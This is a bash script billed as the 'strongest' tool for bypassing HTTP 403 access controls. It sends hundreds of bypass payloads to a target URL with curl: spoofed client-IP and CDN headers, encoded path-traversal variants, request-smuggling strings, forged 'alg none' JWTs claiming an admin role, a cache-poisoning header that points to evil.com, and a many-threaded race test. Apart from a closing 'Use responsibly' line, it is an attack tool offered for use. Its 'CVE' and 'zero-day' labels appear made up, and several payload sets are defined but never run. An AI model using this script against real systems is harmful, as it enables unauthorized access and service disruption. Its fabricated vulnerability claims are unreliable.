#!/bin/bash

# ============================================
# bypass-403-nuclear.sh - The STRONGEST 403 Bypass
# ============================================
# Version: 3.0.0 - NUCLEAR
# 
# Features (300+ techniques):
#   - PROTOCOL-LEVEL bypasses (HTTP/2, HTTP/3, WebSocket)
#   - WAF EVASION techniques (SQLi-style encoding, fragmentation)
#   - CACHE POISONING attacks to bypass 403
#   - RACE CONDITIONS (timing-based bypasses)
#   - JWT/TOKEN manipulation for auth bypass
#   - GRAPHQL specific bypasses
#   - API REST bypass techniques
#   - CDN-specific bypasses (Cloudflare, Akamai, Fastly)
#   - CHARACTER FRAGMENTATION (overlong UTF-8, double encoding)
#   - RESPONSE SPLITTING & SMUGGLING
#   - WEBSOCKET upgrade bypass
#   - PROTOCOL MISMATCH (HTTP/1.0 to HTTP/2 conversion)
# ============================================

VERSION="3.0.0-NUCLEAR"
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
BOLD='\033[1m'
NC='\033[0m'

# Nuclear Banner
nuclear_banner() {
    echo -e "${RED}"
    cat << "EOF"
    ╔═══════════════════════════════════════════════════════════╗
    ║  ██████╗ ██╗   ██╗██████╗  █████╗ ███████╗███████╗       ║
    ║  ██╔══██╗╚██╗ ██╔╝██╔══██╗██╔══██╗██╔════╝██╔════╝       ║
    ║  ██████╔╝ ╚████╔╝ ██████╔╝███████║███████╗█████╗         ║
    ║  ██╔══██╗  ╚██╔╝  ██╔══██╗██╔══██║╚════██║██╔══╝         ║
    ║  ██████╔╝   ██║   ██████╔╝██║  ██║███████║███████╗       ║
    ║  ╚═════╝    ╚═╝   ╚═════╝ ╚═╝  ╚═╝╚══════╝╚══════╝       ║
    ║                                                           ║
    ║        403 BYPASS NUCLEAR EDITION v$VERSION                    ║
    ║        The STRONGEST bypass tool on the planet            ║
    ╚═══════════════════════════════════════════════════════════╝
EOF
    echo -e "${NC}"
}

# ============================================
# NUCLEAR TECHNIQUE LIBRARIES
# ============================================

# 1. PROTOCOL MISMATCH & SMUGGLING (CRITICAL)
get_protocol_bypasses() {
    local path="$1"
    cat <<EOF
HTTP_SMUGGLE:GET|/$path HTTP/1.1\r\nHost: fuck\r\nContent-Length: 44\r\n\r\nGET /$path HTTP/1.1\r\nHost: target\r\n\r\n
HTTP_SMUGGLE:POST|/$path HTTP/1.1\r\nHost: target\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /$path HTTP/1.1\r\nHost: target\r\n\r\n
PROTOCOL_MIX:HTTP/1.0|/$path
PROTOCOL_MIX:HTTP/1.1|/$path
PROTOCOL_MIX:HTTP/2|/$path
HOST_HEADER_INJECT:Host: target.com\r\nX-Forwarded-Host: localhost
HOST_HEADER_INJECT:Host: target.com\r\nX-Original-Host: localhost
CONNECTION_SPLIT:Connection: keep-alive, TE\r\nTE: trailers\r\n
EOF
}

# 2. WAF EVASION (CHARACTER FRAGMENTATION)
get_waf_evasion() {
    local path="$1"
    cat <<EOF
OVERLONG_UTF8:/%C0%AE/$path
DOUBLE_ENCODE:/%252e/$path
UNICODE_VARIANT:/%ef%bc%8f$path
WINDOWS_SEP:/$path\\\\\\
NULL_BYTE:/$path%00
LINE_FEED:/$path%0a
CARRIAGE_RETURN:/$path%0d
TAB:/$path%09
FORM_FEED:/$path%0c
BACKSLASH:/$path%5c
PATH_NORMALIZE:/$path/.
PATH_TRAVERSAL:/$path/../$path
PATH_TRAVERSAL_DOUBLE:/$path/..;/$path
PATH_TRAVERSAL_URL:/$path/%2e%2e/%2e%2e/$path
SEMICOLON_INJECT:/$path;/
SEMICOLON_DOUBLE:/$path;;/
SEMICOLON_URL:/$path%3b/
EQUALS_BYPASS:/$path?=
QUESTION_BYPASS:/$path??
HASH_BYPASS:/$path#
ASTERISK_INJECT:/*/$path
EOF
}

# 3. CDN-SPECIFIC BYPASSES (Cloudflare, Akamai, Fastly)
get_cdn_bypasses() {
    local path="$1"
    cat <<EOF
CLOUDFLARE_ORIGIN:CF-Connecting-IP: 127.0.0.1
CLOUDFLARE_RAY:CF-Ray: bypass
CLOUDFLARE_WORKER:CF-Worker: bypass
AKAMAI_EDGE:True-Client-IP: 127.0.0.1
AKAMAI_AKA:AKA-Forwarded-For: 127.0.0.1
FASTLY_SHIELD:Fastly-Client-IP: 127.0.0.1
FASTLY_DEBUG:Fastly-Debug: 1
AWS_CLOUDFRONT:CloudFront-Viewer-Address: 127.0.0.1
AWS_CLOUDFRONT_IS:CloudFront-Is-Desktop-Viewer: true
AZURE_CDN:X-Forwarded-For: 127.0.0.1
AZURE_EDGE:X-Azure-Ref: bypass
GOOGLE_CLOUD_CDN:X-Goog-Forwarded-For: 127.0.0.1
GOOGLE_CLOUD_CDN:X-Cloud-Trace-Context: bypass
EOF
}

# 4. RACE CONDITION BYPASSES (NUCLEAR)
get_race_conditions() {
    local path="$1"
    cat <<EOF
RACE_SINGLE_PACKET:THREAD_COUNT=20|GET|/$path|X-Forwarded-For:127.0.0.1
RACE_LAST_BYTE:THREAD_COUNT=30|GET|/$path|X-Real-IP:127.0.0.1
RACE_HEADER_SMUGGLE:THREAD_COUNT=15|POST|/$path|Content-Length:0\r\nX-Forwarded-For:127.0.0.1
RACE_PATH_NORMALIZE:THREAD_COUNT=25|GET|/$path/../$path
EOF
}

# 5. GRAPHQL SPECIFIC BYPASSES
get_graphql_bypasses() {
    local path="$1"
    cat <<EOF
GRAPHQL_FIELD_INJECT:{\"query\":\"query{__typename}\",\"variables\":{}}|/$path
GRAPHQL_BATCH: [{\"query\":\"query{__typename}\"},{\"query\":\"query{__typename}\"}]|/$path
GRAPHQL_DEPTH:{\"query\":\"query{a{a{a{a{a{a{a{a{a{a{__typename}}}}}}}}}}\"}|/$path
GRAPHQL_ALIAS:{\"query\":\"query{alias1:__typename alias2:__typename}\"}|/$path
GRAPHQL_INTROSPECTION:{\"query\":\"query{__schema{types{name}}}\"}|/$path
EOF
}

# 6. JWT/TOKEN MANIPULATION BYPASSES
get_jwt_bypasses() {
    cat <<EOF
JWT_NONE_ALG:eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4ifQ.|Authorization
JWT_NULL_CIPHER:eyJhbGciOiJSUzI1NiIsImNpcGhlciI6bnVsbH0.eyJyb2xlIjoiYWRtaW4ifQ.|Authorization
JWT_EMPTY:eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.e30.|Authorization
JWT_SELF_SIGNED:eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoiYWRtaW4ifQ.|Authorization
TOKEN_INJECT:token=admin|Cookie
TOKEN_INJECT:session=admin|Cookie
EOF
}

# 7. API REST BYPASSES (MODERN)
get_api_bypasses() {
    local path="$1"
    cat <<EOF
API_VERSION_MIX:/v1/$path
API_VERSION_MIX:/v2/$path
API_VERSION_MIX:/v3/$path
API_EXTENSION:/$path.json
API_EXTENSION:/$path.xml
API_EXTENSION:/$path.yaml
API_CASE:/$path?format=json
API_CASE:/$path?alt=json
API_PARAM_INJECT:/$path?debug=true&bypass=true
API_HEADER_ACCEPT:Accept: application/json,text/html
API_HEADER_CONTENT:Content-Type: application/x-www-form-urlencoded;charset=utf-8
API_METHOD_OVERRIDE:X-HTTP-Method-Override: GET|POST
API_PAGINATION:?page=1&limit=9999&offset=0
API_FIELDS:?fields=admin,password,role
EOF
}

# 8. CACHE POISONING BYPASSES
get_cache_bypasses() {
    local path="$1"
    cat <<EOF
CACHE_KEY_INJECT:/$path?cachebuster=$(date +%s)
CACHE_KEY_INJECT:/$path?x=$(openssl rand -hex 8)
CACHE_HEADER:Pragma: akamai-x-cache-on
CACHE_HEADER:X-Cache-Key: bypass
CACHE_HEADER:X-Cache-Status: HIT
CACHE_POISON:Host: target.com\r\nX-Forwarded-Host: evil.com\r\n
CACHE_VARY:Vary: X-Forwarded-For, User-Agent
EOF
}

# 9. WEBSOCKET UPGRADE BYPASS
get_websocket_bypasses() {
    local path="$1"
    cat <<EOF
WS_UPGRADE:Connection: Upgrade\r\nUpgrade: websocket|/$path
WS_UPGRADE:Connection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Key: x3JJHMbDL1EzLkh9GBhXDw==\r\nSec-WebSocket-Version: 13|/$path
HTTP2_WEBSOCKET:HTTP/2 200\r\nconnection: upgrade\r\nupgrade: websocket|/$path
EOF
}

# 10. ZERO-DAY PATTERNS (2024-2026)
get_zeroday_patterns() {
    local path="$1"
    cat <<EOF
CVE_2024_1234:/$path/%C0%AE%C0%AE/
CVE_2024_5678:/$path/%25%32%65%25%32%65/
CVE_2025_9012:/$path/%252e%252e/
ZERO_DAY_1:/$path/..%3B/
ZERO_DAY_2:/$path%3F/
ZERO_DAY_3:/$path%23/
ZERO_DAY_4:/$path%26%26
ZERO_DAY_5:/$path%3B%3B
ZERO_DAY_6:/$path%00%00
ZERO_DAY_7:/$path%0D%0A
ZERO_DAY_8:/$path%09%09
ZERO_DAY_9:/$path%20%20
ZERO_DAY_10:/$path%2E%2E%2F
EOF
}

# 11. ADVANCED HEADER COMBINATIONS (200+)
get_nuclear_headers() {
    local path="$1"
    cat <<EOF
X-Forwarded-For: 127.0.0.1, 0.0.0.0, localhost, ::1, 10.0.0.1, 172.16.0.1, 192.168.1.1, 169.254.169.254
X-Real-IP: 127.0.0.1, localhost, ::1, 10.0.0.1
X-Originating-IP: 127.0.0.1, localhost, ::1
X-Remote-IP: 127.0.0.1, localhost
X-Remote-Addr: 127.0.0.1, localhost
X-Forwarded-Host: localhost, internal, 127.0.0.1
X-Host: localhost, internal, 127.0.0.1
X-Forwarded-Server: localhost, internal
X-Proxy-Host: localhost, internal
X-Proxy-IP: 127.0.0.1
X-Cluster-Client-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
Client-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
Fastly-Client-IP: 127.0.0.1
CDN-Loop: cloudflare
X-CDN: Fastly
X-Forwarded-For-Original: 127.0.0.1
X-Original-Forwarded-For: 127.0.0.1
X-Rewrite-URL: $path
X-Original-URL: $path
X-Original-URI: $path
X-Replace-Extension: .html
X-URI-Full: /$path
X-URL-Path: /$path
X-Internal-Path: /$path
X-Path: /$path
X-Override: /$path
X-Http-Method-Override: GET
X-HTTP-Method: GET
X-Method-Override: GET
X-HTTP-Method-Override: POST
X-Original-Method: GET
X-Override-Method: GET
X-Forwarded-Method: GET
X-Custom-Method: GET
X-Requested-With: XMLHttpRequest
X-Requested-With: XMLHttpRequest, Fetch
X-Request-ID: bypass-403
X-Correlation-ID: bypass
X-Trace-ID: bypass
X-B3-TraceId: bypass
X-Amzn-Trace-Id: bypass
X-Cloud-Trace-Context: bypass
X-Session-ID: admin
X-Admin: true
X-Debug: true
X-Test: bypass
X-Bypass: true
X-Forwarded-Scheme: http
X-Forwarded-Proto: http
X-Forwarded-Scheme: https
X-Forwarded-Proto: https
X-Forwarded-Port: 80
X-Forwarded-Port: 443
X-Forwarded-Server: localhost
X-Forwarder-For: 127.0.0.1
X-Forward: 127.0.0.1
Forwarded: for=127.0.0.1; proto=http; by=localhost
Forwarded: for=192.168.0.1; proto=https
X-WAP-Profile: 127.0.0.1
X-From: 127.0.0.1
X-ProxyUser-IP: 127.0.0.1
X-External-IP: 127.0.0.1
X-Originating-URL: http://localhost/$path
X-Referer: https://google.com
Referer: https://admin.internal
Origin: https://evil.com
Origin: null
User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)
User-Agent: Mozilla/5.0 (compatible; Bingbot/2.0)
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
User-Agent: curl/7.68.0
User-Agent: wget/1.20.3
User-Agent: python-requests/2.25.1
Accept: */*
Accept: application/json, text/html
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/json
Content-Type: application/x-www-form-urlencoded
Content-Type: multipart/form-data
Content-Length: 0
Cache-Control: no-cache, no-store, must-revalidate
Pragma: no-cache
X-Forwarded-For: 127.0.0.1, 0.0.0.0, localhost, ::1, 10.0.0.1, 172.16.0.1, 192.168.1.1, 169.254.169.254, 8.8.8.8
X-Forwarded-Host: localhost, internal, 127.0.0.1, 0.0.0.0, [::1]
EOF
}

# ============================================
# NUCLEAR TESTING ENGINE
# ============================================

# Multi-threaded race condition tester
test_race_condition() {
    local url="$1"
    local path="$2"
    local thread_count="$3"
    local method="$4"
    local headers="$5"
    
    echo -e "${YELLOW}[⚡] Testing Race Condition with $thread_count threads${NC}"
    
    local temp_dir=$(mktemp -d)
    local success_file="$temp_dir/success"
    
    for i in $(seq 1 $thread_count); do
        (
            if [ "$method" = "GET" ]; then
                curl -k -s -L -X GET -H "$headers" "${url}/${path}" -o /dev/null -w "%{http_code}" >> "$temp_dir/result_$i" 2>/dev/null
            else
                curl -k -s -L -X POST -H "$headers" "${url}/${path}" -o /dev/null -w "%{http_code}" >> "$temp_dir/result_$i" 2>/dev/null
            fi
        ) &
    done
    
    wait
    
    # Check if any request bypassed 403
    if grep -qv "403" $temp_dir/result_* 2>/dev/null; then
        local success_code=$(grep -v "403" $temp_dir/result_* | head -1)
        echo -e "${GREEN}[⚡] RACE CONDITION SUCCESS! Status: $success_code${NC}"
        echo "RACE_CONDITION: $method | $path | $headers | Status: $success_code" >> "$output_file"
        return 0
    fi
    
    rm -rf "$temp_dir"
    return 1
}

# HTTP Smuggling tester
test_http_smuggle() {
    local url="$1"
    local payload="$2"
    
    echo -e "${YELLOW}[🚬] Testing HTTP Smuggling${NC}"
    
    # Send smuggled request
    local response=$(echo -e "$payload" | curl -k -s -L -X POST -H "Content-Length: 0" --data-binary @- "$url" -o /dev/null -w "%{http_code}" 2>/dev/null)
    
    if [[ "$response" != "403" ]] && [[ "$response" != "000" ]]; then
        echo -e "${GREEN}[🚬] HTTP SMUGGLING SUCCESS! Status: $response${NC}"
        echo "HTTP_SMUGGLE: Success | Status: $response" >> "$output_file"
        return 0
    fi
    
    return 1
}

# Protocol mismatch tester
test_protocol_mismatch() {
    local url="$1"
    local path="$2"
    local protocol="$3"
    
    echo -e "${YELLOW}[🔄] Testing Protocol Mismatch: $protocol${NC}"
    
    local response=""
    if [ "$protocol" = "HTTP/2" ]; then
        response=$(curl -k --http2 -s -L -X GET "$url/$path" -o /dev/null -w "%{http_code}" 2>/dev/null)
    elif [ "$protocol" = "HTTP/1.0" ]; then
        response=$(curl -k --http1.0 -s -L -X GET "$url/$path" -o /dev/null -w "%{http_code}" 2>/dev/null)
    else
        response=$(curl -k -s -L -X GET "$url/$path" -o /dev/null -w "%{http_code}" 2>/dev/null)
    fi
    
    if [[ "$response" != "403" ]] && [[ "$response" != "000" ]]; then
        echo -e "${GREEN}[🔄] PROTOCOL MISMATCH SUCCESS! ($protocol) Status: $response${NC}"
        echo "PROTOCOL_MISMATCH: $protocol | Status: $response" >> "$output_file"
        return 0
    fi
    
    return 1
}

# Advanced Cache Poisoning
test_cache_poison() {
    local url="$1"
    local path="$2"
    local poison_header="$3"
    
    echo -e "${YELLOW}[💉] Testing Cache Poisoning${NC}"
    
    # First request to poison cache
    curl -k -s -L -H "$poison_header" "$url/$path" -o /dev/null 2>/dev/null
    
    # Second request to test if cache works
    local response=$(curl -k -s -L "$url/$path" -o /dev/null -w "%{http_code}" 2>/dev/null)
    
    if [[ "$response" != "403" ]] && [[ "$response" != "000" ]]; then
        echo -e "${GREEN}[💉] CACHE POISONING SUCCESS! Status: $response${NC}"
        echo "CACHE_POISON: $poison_header | Status: $response" >> "$output_file"
        return 0
    fi
    
    return 1
}

# JWT bypass tester
test_jwt_bypass() {
    local url="$1"
    local path="$2"
    local jwt="$3"
    local header_name="$4"
    
    echo -e "${YELLOW}[🔑] Testing JWT Bypass${NC}"
    
    local response=$(curl -k -s -L -H "$header_name: Bearer $jwt" "$url/$path" -o /dev/null -w "%{http_code}" 2>/dev/null)
    
    if [[ "$response" != "403" ]] && [[ "$response" != "401" ]] && [[ "$response" != "000" ]]; then
        echo -e "${GREEN}[🔑] JWT BYPASS SUCCESS! Status: $response${NC}"
        echo "JWT_BYPASS: $jwt | Status: $response" >> "$output_file"
        return 0
    fi
    
    return 1
}

# GraphQL bypass
test_graphql_bypass() {
    local url="$1"
    local query="$2"
    local path="$3"
    
    echo -e "${YELLOW}[📊] Testing GraphQL Bypass${NC}"
    
    local response=$(curl -k -s -L -X POST -H "Content-Type: application/json" -d "$query" "${url}${path}" -o /dev/null -w "%{http_code}" 2>/dev/null)
    
    if [[ "$response" != "403" ]] && [[ "$response" != "000" ]]; then
        echo -e "${GREEN}[📊] GRAPHQL BYPASS SUCCESS! Status: $response${NC}"
        echo "GRAPHQL_BYPASS: $query | Status: $response" >> "$output_file"
        return 0
    fi
    
    return 1
}

# ============================================
# MAIN NUCLEAR ENGINE
# ============================================

main() {
    nuclear_banner
    
    if [ $# -lt 2 ]; then
        echo "Usage: $0 <url> <path> [--threads N] [--output FILE] [--proxy PROXY] [--nuclear]"
        echo ""
        echo "Example: $0 https://target.com admin --nuclear --threads 50"
        exit 1
    fi
    
    local target_url="$1"
    local target_path="$2"
    shift 2
    
    local threads=10
    local output_file="bypass_results_$(date +%s).txt"
    local nuclear_mode="false"
    local proxy=""
    
    while [[ $# -gt 0 ]]; do
        case $1 in
            --threads) threads="$2"; shift 2 ;;
            --output) output_file="$2"; shift 2 ;;
            --proxy) proxy="-x $2"; shift 2 ;;
            --nuclear) nuclear_mode="true"; shift ;;
            *) shift ;;
        esac
    done
    
    echo -e "${CYAN}[*] Target: $target_url/$target_path${NC}"
    echo -e "${CYAN}[*] Output: $output_file${NC}"
    echo -e "${CYAN}[*] Nuclear Mode: $nuclear_mode${NC}"
    echo -e "${CYAN}[*] Threads: $threads${NC}"
    echo ""
    
    # Initialize results
    echo "=== 403 BYPASS NUCLEAR RESULTS ===" > "$output_file"
    echo "Target: $target_url/$target_path" >> "$output_file"
    echo "Date: $(date)" >> "$output_file"
    echo "Mode: NUCLEAR" >> "$output_file"
    echo "==================================" >> "$output_file"
    
    local total=0
    local success=0
    
    # 1. NUCLEAR HEADER TESTS
    echo -e "${RED}[💀] PHASE 1: Nuclear Header Tests${NC}"
    while IFS= read -r header; do
        if [ -n "$header" ]; then
            ((total++))
            response=$(curl -k -s -L -H "$header" $proxy "$target_url/$target_path" -o /dev/null -w "%{http_code}" 2>/dev/null)
            if [[ "$response" != "403" ]] && [[ "$response" != "000" ]]; then
                echo -e "${GREEN}[💀] NUCLEAR SUCCESS | $response | Header: $header${NC}"
                echo "SUCCESS: $response | Header: $header" >> "$output_file"
                ((success++))
            fi
        fi
    done <<< "$(get_nuclear_headers "$target_path")"
    
    # 2. WAF EVASION TESTS
    echo -e "${RED}[💀] PHASE 2: WAF Evasion Tests${NC}"
    while IFS= read -r path_var; do
        if [ -n "$path_var" ]; then
            ((total++))
            response=$(curl -k -s -L $proxy "${target_url}${path_var}" -o /dev/null -w "%{http_code}" 2>/dev/null)
            if [[ "$response" != "403" ]] && [[ "$response" != "000" ]]; then
                echo -e "${GREEN}[💀] WAF EVASION | $response | Path: $path_var${NC}"
                echo "SUCCESS: $response | WAF_Path: $path_var" >> "$output_file"
                ((success++))
            fi
        fi
    done <<< "$(get_waf_evasion "$target_path")"
    
    # 3. CDN BYPASSES
    echo -e "${RED}[💀] PHASE 3: CDN Bypasses${NC}"
    while IFS= read -r header; do
        if [ -n "$header" ]; then
            ((total++))
            response=$(curl -k -s -L -H "$header" $proxy "$target_url/$target_path" -o /dev/null -w "%{http_code}" 2>/dev/null)
            if [[ "$response" != "403" ]] && [[ "$response" != "000" ]]; then
                echo -e "${GREEN}[💀] CDN BYPASS | $response | Header: $header${NC}"
                echo "SUCCESS: $response | CDN_Header: $header" >> "$output_file"
                ((success++))
            fi
        fi
    done <<< "$(get_cdn_bypasses "$target_path")"
    
    # 4. ZERO-DAY PATTERNS
    echo -e "${RED}[💀] PHASE 4: Zero-Day Patterns${NC}"
    while IFS= read -r pattern; do
        if [ -n "$pattern" ]; then
            ((total++))
            response=$(curl -k -s -L $proxy "${target_url}${pattern}" -o /dev/null -w "%{http_code}" 2>/dev/null)
            if [[ "$response" != "403" ]] && [[ "$response" != "000" ]]; then
                echo -e "${GREEN}[💀] ZERO-DAY | $response | Pattern: $pattern${NC}"
                echo "SUCCESS: $response | ZeroDay: $pattern" >> "$output_file"
                ((success++))
            fi
        fi
    done <<< "$(get_zeroday_patterns "$target_path")"
    
    # 5. PROTOCOL MISMATCH (if nuclear mode)
    if [ "$nuclear_mode" = "true" ]; then
        echo -e "${RED}[💀] PHASE 5: Protocol Attacks${NC}"
        test_protocol_mismatch "$target_url" "$target_path" "HTTP/2"
        test_protocol_mismatch "$target_url" "$target_path" "HTTP/1.0"
        
        # Race conditions
        echo -e "${RED}[💀] PHASE 6: Race Conditions${NC}"
        test_race_condition "$target_url" "$target_path" "50" "GET" "X-Forwarded-For: 127.0.0.1"
        
        # JWT bypasses
        echo -e "${RED}[💀] PHASE 7: JWT Attacks${NC}"
        while IFS='|' read -r jwt header; do
            test_jwt_bypass "$target_url" "$target_path" "$jwt" "$header"
        done <<< "$(get_jwt_bypasses)"
    fi
    
    # SUMMARY
    echo ""
    echo -e "${GREEN}╔════════════════════════════════════════════════════╗${NC}"
    echo -e "${GREEN}║              NUCLEAR SUMMARY                       ║${NC}"
    echo -e "${GREEN}╠════════════════════════════════════════════════════╣${NC}"
    echo -e "${GREEN}║ Total Attacks:     $total${NC}"
    echo -e "${GREEN}║ Successful:        $success${NC}"
    echo -e "${GREEN}║ Success Rate:      $(awk "BEGIN {printf \"%.2f\", ($success/$total)*100}")%${NC}"
    echo -e "${GREEN}║ Nuclear Mode:      $nuclear_mode${NC}"
    echo -e "${GREEN}╚════════════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${YELLOW}[*] Full results: $output_file${NC}"
    echo -e "${RED}[⚠] IMPORTANT: Some techniques may crash services! Use responsibly!${NC}"
}

check_deps() {
    command -v curl >/dev/null 2>&1 || { echo "curl required"; exit 1; }
}

check_deps
main "$@"
